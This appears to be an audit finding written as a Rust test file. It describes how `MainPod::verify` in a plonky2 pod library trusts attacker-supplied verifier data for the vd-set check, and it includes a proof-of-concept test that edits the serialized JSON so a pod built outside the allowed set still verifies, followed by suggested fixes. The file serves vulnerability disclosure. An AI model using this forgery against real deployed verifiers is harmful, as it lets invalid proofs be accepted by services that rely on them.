//! # Finding 2 (Medium): native `MainPod::verify` checks vd-set membership of attacker-supplied verifier data
//!
//! ## Where
//!
//! In `src/backends/plonky2/mainpod/mod.rs`, `MainPod::verify` (~L841-861):
//!
//! ```ignore
//! let verifier_data = self.verifier_data();              // from self.verifier_only (JSON)
//! let verifier_data_hash = hash_verifier_data(&verifier_data);
//! if !self.vd_set.contains(verifier_data_hash) { .. }    // membership of the *claimed* vd
//! let rec_main_pod_verifier_circuit_data =
//!     &*cache_get_rec_main_pod_verifier_circuit_data(&self.params);   // actual circuit
//! rec_main_pod_verifier_circuit_data.verify(..)          // proof checked against this one
//! ```
//!
//! The vd-set check runs on `self.verifier_only`, which `deserialize_data` reads from attacker
//! JSON. The proof is verified against the circuit derived from `self.params`. Nothing compares
//! the two. `params` and `vd_set` also come from the serialized pod.
//!
//! ## Impact
//!
//! The native vd-set check is decorative. A MainPod whose circuit is **not** in the vd set passes
//! `verify()` once `verifier_only` is swapped for the verifier data of any member of the set. For
//! example, the pod was built with different `Params`, or the vd set doesn't contain the MainPod
//! circuit at all.
//!
//! The in-circuit recursive check is not affected: when this pod is used as an input to another
//! MainPod, the real verifier data is hashed in-circuit. The gap is in native acceptance, as done
//! by the synchronizer, relayer or any service that verifies a pod directly: "verified pod ⇒ its
//! circuit is in the vd set" does not hold.
//!
//! Related (informational): `verify()` only proves statements *relative to the pod's own vd set*,
//! which also comes from JSON, and the pod id (statements root) does not commit to the vd root.
//! Consumers must check `pod.vd_set().root()` against a trusted root.
//!
//! ## Suggested fix
//!
//! - Require `self.verifier_only == rec_main_pod_verifier_circuit_data.verifier_only`, or drop
//!   the serialized field and hash the locally derived verifier data.
//! - Pin or allowlist `Params`.
//! - Add a `verify_with(expected_vd_root)` style API.

use crate::{
    backends::plonky2::{
        emptypod::cache_get_standard_empty_pod_verifier_circuit_data, mainpod::Prover,
        serialize_verifier_only,
    },
    frontend::{self, MainPodBuilder, SerializedMainPod},
    middleware::{Params, VDSet},
};

/// PoC: prove a MainPod with a vd set that only contains the EmptyPod circuit. The honest pod
/// fails `verify()`. After swapping `verifier_only` to the EmptyPod verifier data, it passes.
#[test]
#[should_panic(expected = "pod with circuit outside vd set verifies")]
fn poc_mainpod_claimed_verifier_data_not_bound() {
    let params = Params::default();
    // vd set that does NOT contain the MainPod circuit, only the EmptyPod circuit
    let empty_vd = cache_get_standard_empty_pod_verifier_circuit_data()
        .verifier_only
        .clone();
    let vd_set = VDSet::new(std::slice::from_ref(&empty_vd));
    let mut builder = MainPodBuilder::new(&params, &vd_set);
    builder.pub_op(frontend::Operation::ne(1, 2)).unwrap();
    let pod = builder.prove(&Prover {}).unwrap();
    assert!(pod.pod.verify().is_err(), "honest pod fails: vd not in set");

    let ser: SerializedMainPod = pod.into();
    let mut json = serde_json::to_value(&ser).unwrap();
    json["data"]["verifier_only"] = serde_json::Value::String(serialize_verifier_only(&empty_vd));
    let ser2: SerializedMainPod = serde_json::from_value(json).unwrap();
    let pod2 = frontend::MainPod::try_from(ser2).unwrap();
    pod2.pod
        .verify()
        .expect("pod with circuit outside vd set verifies");
}
